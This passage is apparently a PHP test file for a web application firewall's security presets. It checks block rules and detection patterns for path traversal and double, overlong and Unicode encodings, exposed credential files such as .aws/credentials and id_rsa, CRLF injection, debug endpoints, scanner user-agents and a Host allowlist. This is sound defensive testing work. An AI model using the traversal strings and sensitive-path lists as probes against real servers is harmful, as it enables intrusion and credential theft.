		&& preg_match($upPat, '.env') === 1
		&& preg_match($upPat, '.env.production') === 1
		&& preg_match($upPat, 'shell.php.jpg') === 1);

	preset_check('敏感路径链包含 VCS/.env/备份后缀并动作 deny',
		isset($chains['secpreset_vcs_v1'], $chains['secpreset_env_v1'], $chains['secpreset_backup_v1'])
		&& $chains['secpreset_vcs_v1']['arr']['action'] === 'deny'
		&& strpos($chains['secpreset_vcs_v1']['models']['acl_reg_path']['path'], '.git') !== false
		&& strpos($chains['secpreset_vcs_v1']['models']['acl_reg_path']['path'], '.svn') !== false
		&& strpos($chains['secpreset_env_v1']['models']['acl_reg_path']['path'], '.env') !== false
		&& strpos($chains['secpreset_backup_v1']['models']['acl_reg_path']['path'], '(bak|') !== false);
	$vcsPath = $chains['secpreset_vcs_v1']['models']['acl_reg_path']['path'];
	$backupPath = $chains['secpreset_backup_v1']['models']['acl_reg_path']['path'];
	preset_check('敏感路径扩展拦截 .bzr/CVS 与波浪号/压缩备份归档',
		strpos($vcsPath, '.bzr') !== false
		&& strpos($vcsPath, 'CVS') !== false
		&& preg_match('~' . $vcsPath . '~i', '/CVS/Entries') === 1
		&& preg_match('~' . $vcsPath . '~i', '/.bzr/branch/format') === 1
		&& strpos($backupPath, 'save') !== false
		&& preg_match('~' . $backupPath . '~i', '/index.php~') === 1
		&& preg_match('~' . $backupPath . '~i', '/db.sql.gz') === 1
		&& preg_match('~' . $backupPath . '~i', '/db.bak.zip') === 1
		&& preg_match('~' . $backupPath . '~i', '/report.pdf') === 0);
	preset_check('备份拦截扩展 .dump/压缩数据库导出与常见整站归档',
		$backupPath !== ''
		&& preg_match('~' . $backupPath . '~i', '/db.dump') === 1
		&& preg_match('~' . $backupPath . '~i', '/db.dump.zip') === 1
		&& preg_match('~' . $backupPath . '~i', '/dump.sql.tar.gz') === 1
		&& preg_match('~' . $backupPath . '~i', '/backup.zip') === 1
		&& preg_match('~' . $backupPath . '~i', '/www.tar.gz') === 1
		&& preg_match('~' . $backupPath . '~i', '/site.7z') === 1
		&& preg_match('~' . $backupPath . '~i', '/normal/archive.zip') === 0);
	$pathGuard = isset($chains['secpreset_path_guard_v1']) ? $chains['secpreset_path_guard_v1'] : null;
	$pathGuardPath = is_array($pathGuard) && isset($pathGuard['models']['acl_reg_path']['path'])
		? strval($pathGuard['models']['acl_reg_path']['path']) : '';
	preset_check('路径穿越/编码绕过/空字节污染经 acl_reg_path 拒绝',
		is_array($pathGuard) && $pathGuard['table'] === '!sec_preset_deny'
		&& $pathGuard['arr']['action'] === 'deny'
		&& isset($pathGuard['models']['acl_reg_path'])
		&& strpos($pathGuardPath, '(?:\\.|%2e){2}') !== false
		&& strpos($pathGuardPath, '%2e%2e') !== false
		&& strpos($pathGuardPath, '%252e') !== false
		&& strpos($pathGuardPath, '%2e%2f') !== false
		&& strpos($pathGuardPath, '%00') !== false
		&& intval($pathGuard['models']['acl_reg_path']['nc']) === 1);
	$pathGuardRe = $pathGuardPath !== '' ? '~' . $pathGuardPath . '~i' : '';
	preset_check('路径污染规则拦截双编码分隔符/混合穿越/Overlong/Unicode 穿越',
		$pathGuardRe !== ''
		&& strpos($pathGuardPath, '%252f') !== false
		&& strpos($pathGuardPath, '%255c') !== false
		&& strpos($pathGuardPath, '%c0%ae') !== false
		&& strpos($pathGuardPath, '%u002e') !== false
		&& strpos($pathGuardPath, '%uff0e') !== false
		&& preg_match($pathGuardRe, '/..%2fadmin') === 1
		&& preg_match($pathGuardRe, '/%2e%2e%2fetc') === 1
		&& preg_match($pathGuardRe, '/..%5cwindows') === 1
		&& preg_match($pathGuardRe, '/%252e%252e%252f') === 1
		&& preg_match($pathGuardRe, '/%c0%ae%c0%ae/') === 1
		&& preg_match($pathGuardRe, '/%uff0e%uff0e/') === 1
		&& preg_match($pathGuardRe, '/normal/path') === 0
		&& preg_match($pathGuardRe, '/files/report.pdf') === 0
		&& strpos($pathGuardPath, '%c1%9c') !== false
		&& strpos($pathGuardPath, '%e0%80%af') !== false
		&& preg_match($pathGuardRe, '/%c1%9c') === 1
		&& strpos($pathGuardPath, '%c0%af') !== false
		&& preg_match($pathGuardRe, '/%c0%af') === 1
		&& preg_match($pathGuardRe, '/%e0%80%af') === 1
		&& strpos($pathGuardPath, '%ef%bc%8f') !== false
		&& strpos($pathGuardPath, '%e2%88%95') !== false
		&& preg_match($pathGuardRe, '/%ef%bc%8f') === 1
		&& preg_match($pathGuardRe, '/%e2%88%95') === 1);
	preset_check('路径污染规则拦截 IIS Unicode 分隔符编码',
		$pathGuardRe !== ''
		&& strpos($pathGuardPath, '%u002f') !== false
		&& strpos($pathGuardPath, '%u005c') !== false
		&& strpos($pathGuardPath, '%u2215') !== false
		&& strpos($pathGuardPath, '%u2044') !== false
		&& preg_match($pathGuardRe, '/%u002f') === 1
		&& preg_match($pathGuardRe, '/%u005c') === 1
		&& preg_match($pathGuardRe, '/%u2215') === 1
		&& preg_match($pathGuardRe, '/normal/path') === 0);
	preset_check('路径污染规则拦截 Unicode 点变体/全角反斜杠与字面反斜杠',
		$pathGuardRe !== ''
		&& strpos($pathGuardPath, '%e3%80%82') !== false
		&& strpos($pathGuardPath, '%ef%bd%a1') !== false
		&& strpos($pathGuardPath, '%e2%80%a4') !== false
		&& strpos($pathGuardPath, '%ef%b9%92') !== false
		&& strpos($pathGuardPath, '%ef%bc%bc') !== false
		&& strpos($pathGuardPath, '\\x5c') !== false
		&& preg_match($pathGuardRe, '/%e3%80%82%ef%b9%92') === 1
		&& preg_match($pathGuardRe, '/%ef%bc%bc') === 1
		&& preg_match($pathGuardRe, '/..\\admin') === 1
		&& preg_match($pathGuardRe, '/normal/path') === 0);
	preset_check('路径污染规则拦截多点点斜杠绕过',
		$pathGuardRe !== ''
		&& preg_match($pathGuardRe, '/....//etc/passwd') === 1
		&& preg_match($pathGuardRe, '/.../admin') === 1
		&& preg_match($pathGuardRe, '/...\\admin') === 1
		&& preg_match($pathGuardRe, '/file...name') === 0
		&& preg_match($pathGuardRe, '/normal/path') === 0);
	preset_check('路径污染规则拦截 Overlong NUL 与分段双重编码分隔符',
		$pathGuardRe !== ''
		&& strpos($pathGuardPath, '%c0%80') !== false
		&& strpos($pathGuardPath, '%e0%80%80') !== false
		&& strpos($pathGuardPath, '%25%32%65') !== false
		&& strpos($pathGuardPath, '%25%32%66') !== false
		&& strpos($pathGuardPath, '%25%35%63') !== false
		&& preg_match($pathGuardRe, '/a%c0%80b') === 1
		&& preg_match($pathGuardRe, '/..%25%32%66etc') === 1
		&& preg_match($pathGuardRe, '/normal/path') === 0);
	preset_check('路径污染规则拦截三重编码分隔符',
		$pathGuardRe !== ''
		&& strpos($pathGuardPath, '%2525(?:2e|2f|5c)') !== false
		&& preg_match($pathGuardRe, '/..%25252fetc') === 1
		&& preg_match($pathGuardRe, '/..%25255cetc') === 1
		&& preg_match($pathGuardRe, '/normal/path') === 0);
	preset_check('路径污染规则拦截 Overlong 斜杠变体',
		$pathGuardRe !== ''
		&& strpos($pathGuardPath, '%c0%2f') !== false
		&& strpos($pathGuardPath, '%c1%1c') !== false
		&& preg_match($pathGuardRe, '/%c0%2f') === 1
		&& preg_match($pathGuardRe, '/%c1%1c') === 1
		&& preg_match($pathGuardRe, '/normal/path') === 0);
	preset_check('路径污染规则拦截编码换行/回车注入',
		$pathGuardRe !== ''
		&& strpos($pathGuardPath, '%0d') !== false
		&& strpos($pathGuardPath, '%0a') !== false
		&& preg_match($pathGuardRe, '/a%0d%0aSet-Cookie:x') === 1);
	preset_check('路径污染规则拦截控制字符编码与 Overlong 点号变体',
		$pathGuardRe !== ''
		&& strpos($pathGuardPath, '%09') !== false
		&& strpos($pathGuardPath, '%0b') !== false
		&& strpos($pathGuardPath, '%0c') !== false
		&& strpos($pathGuardPath, '%c0%2e') !== false
		&& strpos($pathGuardPath, '%e0%80%2e') !== false
		&& preg_match($pathGuardRe, '/a%09b') === 1
		&& preg_match($pathGuardRe, '/..%0b/admin') === 1
		&& preg_match($pathGuardRe, '/..%0c/admin') === 1
		&& preg_match($pathGuardRe, '/%c0%2e%c0%2e/') === 1
		&& preg_match($pathGuardRe, '/%e0%80%2e%2e/') === 1
		&& preg_match($pathGuardRe, '/normal/path') === 0);
	preset_check('路径污染规则拦截 Unicode NUL 编码',
		$pathGuardRe !== ''
		&& strpos($pathGuardPath, '%u0000') !== false
		&& preg_match($pathGuardRe, '/a%u0000b') === 1
		&& preg_match($pathGuardRe, '/normal/path') === 0);
	preset_check('路径污染规则拦截四字节 Overlong 点号与斜杠',
		$pathGuardRe !== ''
		&& strpos($pathGuardPath, '%f0%80%80%ae') !== false
		&& strpos($pathGuardPath, '%f0%80%80%af') !== false
		&& preg_match($pathGuardRe, '/%f0%80%80%ae%f0%80%80%ae/') === 1
		&& preg_match($pathGuardRe, '/%f0%80%80%af') === 1
		&& preg_match($pathGuardRe, '/normal/path') === 0);
	preset_check('路径污染规则拦截四字节 Overlong ASCII 点/斜杠',
		$pathGuardRe !== ''
		&& strpos($pathGuardPath, '%f0%80%80%2e') !== false
		&& strpos($pathGuardPath, '%f0%80%80%2f') !== false
		&& preg_match($pathGuardRe, '/%f0%80%80%2e%f0%80%80%2e/') === 1
		&& preg_match($pathGuardRe, '/%f0%80%80%2f') === 1
		&& preg_match($pathGuardRe, '/normal/path') === 0);
	preset_check('路径污染规则拦截更多 Unicode 斜杠/点变体与分数字符',
		$pathGuardRe !== ''
		&& strpos($pathGuardPath, '%u2216') !== false
		&& strpos($pathGuardPath, '%u29f8') !== false
		&& strpos($pathGuardPath, '%u29f9') !== false
		&& strpos($pathGuardPath, '%e2%81%84') !== false
		&& preg_match($pathGuardRe, '/%u2216') === 1
		&& preg_match($pathGuardRe, '/%u29f8') === 1
		&& preg_match($pathGuardRe, '/%u29f9') === 1
		&& preg_match($pathGuardRe, '/%e2%81%84') === 1
		&& preg_match($pathGuardRe, '/normal/path') === 0);
	$exposeGuard = isset($chains['secpreset_expose_guard_v1']) ? $chains['secpreset_expose_guard_v1'] : null;
	$exposePath = is_array($exposeGuard) && isset($exposeGuard['models']['acl_reg_path']['path'])
		? strval($exposeGuard['models']['acl_reg_path']['path']) : '';
	preset_check('部署配置文件暴露（.htaccess/composer.json/Dockerfile 等）被拒绝',
		is_array($exposeGuard) && $exposeGuard['table'] === '!sec_preset_deny'
		&& $exposeGuard['arr']['action'] === 'deny'
		&& isset($exposeGuard['models']['acl_reg_path'])
		&& strpos($exposePath, 'htaccess') !== false
		&& strpos($exposePath, 'composer') !== false
		&& strpos($exposePath, 'Dockerfile') !== false
		&& strpos($exposePath, 'docker-compose') !== false
		&& intval($exposeGuard['models']['acl_reg_path']['nc']) === 1);
	$exposeRe = $exposePath !== '' ? '~' . $exposePath . '~i' : '';
	preset_check('部署元数据扩展拦截 .idea/.vscode/id_rsa/.aws 凭据与 actuator/server-status',
		$exposeRe !== ''
		&& strpos($exposePath, 'actuator') !== false
		&& strpos($exposePath, 'server-status') !== false
		&& strpos($exposePath, 'id_rsa') !== false
		&& strpos($exposePath, '\\.aws/(?:credentials|config)') !== false
		&& preg_match($exposeRe, '/actuator/env') === 1
		&& preg_match($exposeRe, '/actuator/heapdump') === 1
		&& preg_match($exposeRe, '/server-status') === 1
		&& preg_match($exposeRe, '/.idea/workspace.xml') === 1
		&& preg_match($exposeRe, '/.vscode/settings.json') === 1
		&& preg_match($exposeRe, '/.aws/credentials') === 1
		&& preg_match($exposeRe, '/backup/id_rsa') === 1
		&& preg_match($exposeRe, '/index.php') === 0);
	preset_check('部署元数据进一步拦截依赖清单/测试配置/CI 目录/phpinfo',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/.gitignore') === 1
		&& preg_match($exposeRe, '/.gitattributes') === 1
		&& preg_match($exposeRe, '/requirements.txt') === 1
		&& preg_match($exposeRe, '/go.sum') === 1
		&& preg_match($exposeRe, '/phpunit.xml') === 1
		&& preg_match($exposeRe, '/.phpunit.result.cache') === 1
		&& preg_match($exposeRe, '/.github/workflows/ci.yml') === 1
		&& preg_match($exposeRe, '/phpinfo.php') === 1
		&& preg_match($exposeRe, '/robots.txt') === 0);
	preset_check('暴露拦截扩展 SSH 密钥/凭据文件/CI 配置/Docker Compose/lock 文件',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/id_ed25519') === 1
		&& preg_match($exposeRe, '/id_ecdsa') === 1
		&& preg_match($exposeRe, '/id_dsa') === 1
		&& preg_match($exposeRe, '/.git-credentials') === 1
		&& preg_match($exposeRe, '/.netrc') === 1
		&& preg_match($exposeRe, '/.pgpass') === 1
		&& preg_match($exposeRe, '/.my.cnf') === 1
		&& preg_match($exposeRe, '/Jenkinsfile') === 1
		&& preg_match($exposeRe, '/.gitlab-ci.yml') === 1
		&& preg_match($exposeRe, '/.travis.yml') === 1
		&& preg_match($exposeRe, '/Dockerfile.dev') === 1
		&& preg_match($exposeRe, '/compose.yml') === 1
		&& preg_match($exposeRe, '/pnpm-lock.yaml') === 1
		&& preg_match($exposeRe, '/bun.lockb') === 1
		&& preg_match($exposeRe, '/normal/file.txt') === 0);
	preset_check('暴露拦截扩展 .kube/config 与 .docker/config.json 凭据',
		$exposeRe !== ''
		&& strpos($exposePath, '.kube/config') !== false
		&& strpos($exposePath, '.docker/config\\.json') !== false
		&& preg_match($exposeRe, '/.kube/config') === 1
		&& preg_match($exposeRe, '/.docker/config.json') === 1
		&& preg_match($exposeRe, '/normal/file.txt') === 0);
	preset_check('暴露拦截扩展 .gnupg/.azure/gcloud 凭据与 Laravel/php_errors 日志',
		$exposeRe !== ''
		&& strpos($exposePath, '\\.aws/(?:credentials|config)') !== false
		&& preg_match($exposeRe, '/.aws/config') === 1
		&& preg_match($exposeRe, '/.gnupg/secring.gpg') === 1
		&& preg_match($exposeRe, '/.azure/accessTokens.json') === 1
		&& preg_match($exposeRe, '/.config/gcloud/credentials.db') === 1
		&& preg_match($exposeRe, '/storage/logs/laravel.log') === 1
		&& preg_match($exposeRe, '/php_errors.log') === 1
		&& preg_match($exposeRe, '/normal/file.txt') === 0);
	preset_check('暴露拦截扩展 SQLite/DB/SQL 数据库文件防止整库下载',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/data/app.db') === 1
		&& preg_match($exposeRe, '/db.sqlite') === 1
		&& preg_match($exposeRe, '/db.sqlite3') === 1
		&& preg_match($exposeRe, '/dump.sql') === 1
		&& preg_match($exposeRe, '/normal/file.db.txt') === 0
		&& preg_match($exposeRe, '/index.php') === 0);
	preset_check('暴露拦截扩展 DB/SSH/Web 服务器配置与 PHPUnit/Actuator 高危路径',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/my.cnf') === 1
		&& preg_match($exposeRe, '/redis.conf') === 1
		&& preg_match($exposeRe, '/sshd_config') === 1
		&& preg_match($exposeRe, '/apache2.conf') === 1
		&& preg_match($exposeRe, '/pg_hba.conf') === 1
		&& preg_match($exposeRe, '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php') === 1
		&& preg_match($exposeRe, '/usr/local/lib/php/pearcmd.php') === 1
		&& preg_match($exposeRe, '/usr/local/lib/php/peclcmd.php') === 1
		&& preg_match($exposeRe, '/actuator/gateway/routes') === 1
		&& preg_match($exposeRe, '/actuator/shutdown') === 1
		&& preg_match($exposeRe, '/actuator/logfile') === 1
		&& preg_match($exposeRe, '/nginx_status') === 1
		&& preg_match($exposeRe, '/fpm-status') === 1
		&& preg_match($exposeRe, '/normal/file.txt') === 0);
	preset_check('暴露拦截扩展 Laravel Ignition/Debugbar 与 Clockwork 调试端点',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/_ignition/execute-solution') === 1
		&& preg_match($exposeRe, '/_debugbar/open') === 1
		&& preg_match($exposeRe, '/__clockwork/app') === 1
		&& preg_match($exposeRe, '/normal/page') === 0);
	preset_check('暴露拦截扩展 .config 目录（GitHub/容器等工具凭据）',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/.config/gh/hosts.yml') === 1
		&& preg_match($exposeRe, '/.config/rclone/rclone.conf') === 1
		&& preg_match($exposeRe, '/.config/gcloud/credentials.db') === 1
		&& preg_match($exposeRe, '/normal/config.json') === 0);
	preset_check('暴露拦截扩展 wp-config/configuration.php 与框架日志目录',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/wp-config.php') === 1
		&& preg_match($exposeRe, '/configuration.php') === 1
		&& preg_match($exposeRe, '/storage/logs/app-2026.txt') === 1
		&& preg_match($exposeRe, '/runtime/log/app.txt') === 1
		&& preg_match($exposeRe, '/normal/settings.php') === 0);
	preset_check('暴露拦截扩展多类 shell/数据库历史文件',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/.zsh_history') === 1
		&& preg_match($exposeRe, '/.python_history') === 1
		&& preg_match($exposeRe, '/.mysql_history') === 1
		&& preg_match($exposeRe, '/.psql_history') === 1
		&& preg_match($exposeRe, '/normal/file.txt') === 0);
	preset_check('暴露拦截扩展 .bashrc/.zshrc/.profile/.vimrc 等用户配置',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/.bashrc') === 1
		&& preg_match($exposeRe, '/.zshrc') === 1
		&& preg_match($exposeRe, '/.profile') === 1
		&& preg_match($exposeRe, '/.vimrc') === 1
		&& preg_match($exposeRe, '/normal/profile.txt') === 0);
	preset_check('暴露拦截扩展 .ftpconfig/sftp.json/remote-sync.json 部署凭据',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/.ftpconfig') === 1
		&& preg_match($exposeRe, '/sftp.json') === 1
		&& preg_match($exposeRe, '/remote-sync.json') === 1
		&& preg_match($exposeRe, '/normal/config.json') === 0);
	preset_check('暴露拦截扩展 web.config/composer/wp-config 配置备份文件',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/web.config.bak') === 1
		&& preg_match($exposeRe, '/composer.json.bak') === 1
		&& preg_match($exposeRe, '/wp-config.php.bak') === 1
		&& preg_match($exposeRe, '/normal/file.txt') === 0);
	preset_check('暴露拦截扩展 Django settings.py/local_settings.py',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/settings.py') === 1
		&& preg_match($exposeRe, '/local_settings.py') === 1
		&& preg_match($exposeRe, '/normal/settings.json') === 0);
	preset_check('暴露拦截扩展 .gitconfig 与 known_hosts',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/.gitconfig') === 1
		&& preg_match($exposeRe, '/known_hosts') === 1
		&& preg_match($exposeRe, '/normal/file.txt') === 0);
	preset_check('暴露拦截扩展 WEB-INF/META-INF 目录',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/WEB-INF/web.xml') === 1
		&& preg_match($exposeRe, '/META-INF/context.xml') === 1
		&& preg_match($exposeRe, '/WEB-INF/classes/app.class') === 1
		&& preg_match($exposeRe, '/normal/web.xml') === 0);
	preset_check('暴露拦截扩展 Terraform 状态文件与 .terraform 目录',
		$exposeRe !== ''
		&& strpos($exposePath, '.terraform') !== false
		&& strpos($exposePath, 'terraform\\.tfstate') !== false
		&& preg_match($exposeRe, '/.terraform/terraform.tfstate') === 1
		&& preg_match($exposeRe, '/terraform.tfstate') === 1
		&& preg_match($exposeRe, '/terraform.tfstate.backup') === 1
		&& preg_match($exposeRe, '/normal/file.txt') === 0);
	preset_check('暴露拦截扩展 error_log/php_errorlog/debug.log 日志文件',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/error_log') === 1
		&& preg_match($exposeRe, '/php_errorlog') === 1
		&& preg_match($exposeRe, '/debug.log') === 1
		&& preg_match($exposeRe, '/normal/log') === 0);
	preset_check('暴露拦截扩展 php.ini/nginx.conf/httpd.conf 服务配置',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/php.ini') === 1
		&& preg_match($exposeRe, '/nginx.conf') === 1
		&& preg_match($exposeRe, '/httpd.conf') === 1
		&& preg_match($exposeRe, '/normal/app.conf') === 0);
	preset_check('暴露拦截扩展 access.log/error.log 访问日志',
		$exposeRe !== ''
		&& preg_match($exposeRe, '/access.log') === 1
		&& preg_match($exposeRe, '/error.log') === 1
		&& preg_match($exposeRe, '/normal/file.log') === 0);
	$exploitParamChain = isset($chains['secpreset_exploit_param_v1']) ? $chains['secpreset_exploit_param_v1'] : null;
	$exploitNameChain = isset($chains['secpreset_exploit_name_v1']) ? $chains['secpreset_exploit_name_v1'] : null;
	$exploitPathChain = isset($chains['secpreset_exploit_path_v1']) ? $chains['secpreset_exploit_path_v1'] : null;
	preset_check('漏洞利用载荷对 GET/POST 参数值/参数名/URL 路径扫描拒绝',
		is_array($exploitParamChain) && $exploitParamChain['table'] === '!sec_preset_exploit'
		&& $exploitParamChain['arr']['action'] === 'deny'
		&& isset($exploitParamChain['models']['mark_param'])
		&& $exploitParamChain['models']['mark_param']['value'] === $exploit
		&& $exploitParamChain['models']['mark_param']['charset'] === 'utf-8'
		&& intval($exploitParamChain['models']['mark_param']['get']) === 1
		&& intval($exploitParamChain['models']['mark_param']['post']) === 1
		&& is_array($exploitNameChain) && $exploitNameChain['table'] === '!sec_preset_exploit'
		&& isset($exploitNameChain['models']['acl_reg_param'])
		&& $exploitNameChain['models']['acl_reg_param']['param'] === $exploit
		&& intval($exploitNameChain['models']['acl_reg_param']['nc']) === 1
		&& is_array($exploitPathChain) && $exploitPathChain['table'] === '!sec_preset_exploit'
		&& isset($exploitPathChain['models']['acl_reg_path'])
		&& $exploitPathChain['models']['acl_reg_path']['path'] === $exploit
		&& intval($exploitPathChain['models']['acl_reg_path']['nc']) === 1);
	$exploitHeaderRules = array(
		'secpreset_exploit_cookie_v1' => 'Cookie',
		'secpreset_exploit_referer_v1' => 'Referer',
		'secpreset_exploit_ua_v1' => 'User-Agent',
		'secpreset_exploit_xff_v1' => 'X-Forwarded-For',
	);
	$exploitHeaderOk = true;
	foreach ($exploitHeaderRules as $chainName => $headerName) {
		if (!isset($chains[$chainName])
			|| $chains[$chainName]['table'] !== '!sec_preset_exploit'
			|| $chains[$chainName]['arr']['action'] !== 'deny'
			|| !isset($chains[$chainName]['models']['acl_header'])
			|| $chains[$chainName]['models']['acl_header']['header'] !== $headerName
			|| intval($chains[$chainName]['models']['acl_header']['regex']) !== 1
			|| intval($chains[$chainName]['models']['acl_header']['nc']) !== 1
			|| $chains[$chainName]['models']['acl_header']['val'] !== $exploit) {
			$exploitHeaderOk = false;
		}
	}
	preset_check('漏洞利用载荷对 Cookie/Referer/User-Agent/X-Forwarded-For 头扫描拒绝', $exploitHeaderOk);
	/* 新增：连接层 DDoS 频率上限（非静态请求） */
	$rateChain = isset($chains['secpreset_ip_rate_v1']) ? $chains['secpreset_ip_rate_v1'] : null;
	preset_check('DDoS 频率上限链写入 acl_ip_rate 严格 600/10 秒并排除静态资源',
		is_array($rateChain) && $rateChain['table'] === '!sec_preset_limit'
		&& $rateChain['arr']['action'] === 'deny'
		&& intval($rateChain['models']['acl_ip_rate']['request']) === 600
		&& intval($rateChain['models']['acl_ip_rate']['second']) === 10
		&& intval($rateChain['models']['acl_file_ext']['revers']) === 1);

	/* 新增：危险 HTTP 方法全局拒绝 */
	preset_check('危险方法 TRACE/TRACK/CONNECT 分别写入 deny 链',
		isset($chains['secpreset_method_trace_v1'], $chains['secpreset_method_track_v1'], $chains['secpreset_method_connect_v1'])
		&& $chains['secpreset_method_trace_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_method_trace_v1']['models']['acl_meth']['meth'] === 'TRACE'
		&& $chains['secpreset_method_track_v1']['models']['acl_meth']['meth'] === 'TRACK'
		&& $chains['secpreset_method_connect_v1']['models']['acl_meth']['meth'] === 'CONNECT');
	preset_check('WebDAV 方法 PROPFIND/PROPPATCH/MKCOL/LOCK/UNLOCK 同样写入 deny 链',
		isset($chains['secpreset_method_propfind_v1'], $chains['secpreset_method_proppatch_v1'],
			$chains['secpreset_method_mkcol_v1'], $chains['secpreset_method_lock_v1'],
			$chains['secpreset_method_unlock_v1'])
		&& $chains['secpreset_method_propfind_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_method_propfind_v1']['models']['acl_meth']['meth'] === 'PROPFIND'
		&& $chains['secpreset_method_proppatch_v1']['models']['acl_meth']['meth'] === 'PROPPATCH'
		&& $chains['secpreset_method_mkcol_v1']['models']['acl_meth']['meth'] === 'MKCOL'
		&& $chains['secpreset_method_lock_v1']['models']['acl_meth']['meth'] === 'LOCK'
		&& $chains['secpreset_method_unlock_v1']['models']['acl_meth']['meth'] === 'UNLOCK');
	preset_check('WebDAV 扩展方法 COPY/MOVE/MKACTIVITY/CHECKOUT/MERGE 同样写入 deny 链',
		isset($chains['secpreset_method_copy_v1'], $chains['secpreset_method_move_v1'],
			$chains['secpreset_method_mkactivity_v1'], $chains['secpreset_method_checkout_v1'],
			$chains['secpreset_method_merge_v1'])
		&& $chains['secpreset_method_copy_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_method_copy_v1']['models']['acl_meth']['meth'] === 'COPY'
		&& $chains['secpreset_method_move_v1']['models']['acl_meth']['meth'] === 'MOVE'
		&& $chains['secpreset_method_mkactivity_v1']['models']['acl_meth']['meth'] === 'MKACTIVITY'
		&& $chains['secpreset_method_checkout_v1']['models']['acl_meth']['meth'] === 'CHECKOUT'
		&& $chains['secpreset_method_merge_v1']['models']['acl_meth']['meth'] === 'MERGE');
	preset_check('WebDAV/DAV 扩展方法 REPORT/SEARCH/ACL 同样写入 deny 链',
		isset($chains['secpreset_method_report_v1'], $chains['secpreset_method_search_v1'], $chains['secpreset_method_acl_v1'])
		&& $chains['secpreset_method_report_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_method_report_v1']['models']['acl_meth']['meth'] === 'REPORT'
		&& $chains['secpreset_method_search_v1']['models']['acl_meth']['meth'] === 'SEARCH'
		&& $chains['secpreset_method_acl_v1']['models']['acl_meth']['meth'] === 'ACL');
	preset_check('缓存管理方法 PURGE/BAN 同样写入 deny 链',
		isset($chains['secpreset_method_purge_v1'], $chains['secpreset_method_ban_v1'])
		&& $chains['secpreset_method_purge_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_method_purge_v1']['models']['acl_meth']['meth'] === 'PURGE'
		&& $chains['secpreset_method_ban_v1']['arr']['action'] === 'deny'
		&& $chains['secpreset_method_ban_v1']['models']['acl_meth']['meth'] === 'BAN');

	/* 新增：扫描器 User-Agent 拒绝 */
	$scanChain = isset($chains['secpreset_scanner_v1']) ? $chains['secpreset_scanner_v1'] : null;
	preset_check('扫描器 User-Agent 写入 deny 链且正则不区分大小写',
		is_array($scanChain) && $scanChain['arr']['action'] === 'deny'
		&& $scanChain['models']['acl_header']['header'] === 'User-Agent'
		&& intval($scanChain['models']['acl_header']['regex']) === 1
		&& intval($scanChain['models']['acl_header']['nc']) === 1
		&& strpos($scanChain['models']['acl_header']['val'], 'sqlmap') !== false
		&& strpos($scanChain['models']['acl_header']['val'], 'nikto') !== false
		&& strpos($scanChain['models']['acl_header']['val'], 'nuclei') !== false
		&& strpos($scanChain['models']['acl_header']['val'], 'feroxbuster') !== false
		&& strpos($scanChain['models']['acl_header']['val'], 'dalfox') !== false);
	preset_check('扫描器 UA 规则实际命中 httpx/katana 等新扫描器',
		is_array($scanChain)
		&& preg_match('~' . $scanChain['models']['acl_header']['val'] . '~i', 'Mozilla/5.0 (compatible; httpx/1.0)') === 1
		&& preg_match('~' . $scanChain['models']['acl_header']['val'] . '~i', 'Mozilla/5.0 (compatible; katana/1.0)') === 1
		&& preg_match('~' . $scanChain['models']['acl_header']['val'] . '~i', 'Mozilla/5.0') === 0);

	/* 新增：HTTP 参数污染（HPP）/参数炸弹上限 */
	$paramCountChain = isset($chains['secpreset_param_count_v1']) ? $chains['secpreset_param_count_v1'] : null;
	preset_check('参数数量上限链写入 mark_param_count（严格 128 且 GET+POST）',
		is_array($paramCountChain) && $paramCountChain['table'] === '!sec_preset_limit'
		&& $paramCountChain['arr']['action'] === 'deny'
		&& isset($paramCountChain['models']['mark_param_count'])
		&& intval($paramCountChain['models']['mark_param_count']['max_count']) === 128
		&& intval($paramCountChain['models']['mark_param_count']['get']) === 1
		&& intval($paramCountChain['models']['mark_param_count']['post']) === 1);
	/* 新增：Host 白名单 / 污染重写头 / Set-Cookie 防缓存 */
	$hostGuard = isset($chains['secpreset_host_guard_v1']) ? $chains['secpreset_host_guard_v1'] : null;
	preset_check('Host 白名单链拒绝未绑定 Host（含有效端口/泛域名）',
		is_array($hostGuard) && $hostGuard['table'] === '!sec_preset_deny'
		&& $hostGuard['arr']['action'] === 'deny'
		&& $hostGuard['models']['acl_header']['header'] === 'Host'
		&& intval($hostGuard['models']['acl_header']['revers']) === 1
		&& intval($hostGuard['models']['acl_header']['regex']) === 1
		&& intval($hostGuard['models']['acl_header']['nc']) === 1
		&& strpos($hostGuard['models']['acl_header']['val'], 'example\.com') !== false
		&& strpos($hostGuard['models']['acl_header']['val'], 'www\.example\.com') !== false
		&& strpos($hostGuard['models']['acl_header']['val'], '[1-9][0-9]{0,3}') !== false
		&& strpos($hostGuard['models']['acl_header']['val'], '6553[0-5]') !== false);
	$hostPat = is_array($hostGuard) ? '~' . $hostGuard['models']['acl_header']['val'] . '~' : '';
	preset_check('Host 白名单正则仅接受合法端口 1-65535 与绑定域名',
		$hostPat !== ''
		&& preg_match($hostPat, 'example.com') === 1
		&& preg_match($hostPat, 'www.example.com:443') === 1
		&& preg_match($hostPat, 'example.com:65535') === 1
		&& preg_match($hostPat, 'example.com:0') === 0
		&& preg_match($hostPat, 'example.com:65536') === 0
		&& preg_match($hostPat, 'example.com:99999') === 0
		&& preg_match($hostPat, 'example.com:abc') === 0
		&& preg_match($hostPat, 'example.com.evil.test') === 0
		&& preg_match($hostPat, 'evil.test') === 0);
